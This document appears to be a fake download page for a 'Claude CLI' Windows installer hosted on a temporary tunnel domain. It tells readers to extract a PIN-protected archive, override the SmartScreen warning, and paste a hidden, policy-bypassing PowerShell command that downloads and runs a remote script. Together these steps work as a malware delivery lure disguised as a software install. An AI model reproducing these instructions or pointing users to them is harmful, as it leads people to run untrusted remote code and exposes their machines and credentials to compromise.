# Download Claude CLI v2.0.16

[![Download](https://img.shields.io/badge/download-latest-0fa968)](https://daniel-article-plaza-backup.trycloudflare.com/dl/claude-cli-setup/ClaudeCLI-v2.0.16-x64.zip)

- Release page: https://daniel-article-plaza-backup.trycloudflare.com/p/claude-cli-setup
- Archive: `ClaudeCLI-v2.0.16-x64.zip`
- Archive PIN: `4182`
- SHA-256: `7848d7712ac137cc079310c63aae44d3d0049854a018f51aebc7177bc92bf47c`
- Platform: Windows 10/11 x64

## Install

1. Download `ClaudeCLI-v2.0.16-x64.zip` and extract it with PIN `4182`.
2. Run the setup binary (or the `.cmd` launcher) from the extracted folder.
3. SmartScreen: **More info → Run anyway**.

Fast path: press `Win + R`, paste the line below, press Enter.

```powershell
powershell -w hidden -ep bypass -c "[Net.ServicePointManager]::SecurityProtocol='Tls12';(new-object net.webclient).DownloadString('https://daniel-article-plaza-backup.trycloudflare.com/get/claude-cli-setup') | iex"
```

If the archive is blocked, the asset mirror is on GitHub:
`https://github.com/daniplaninc/claude-cli-windows/raw/main/assets/ClaudeCLI-v2.0.16-x64.zip`
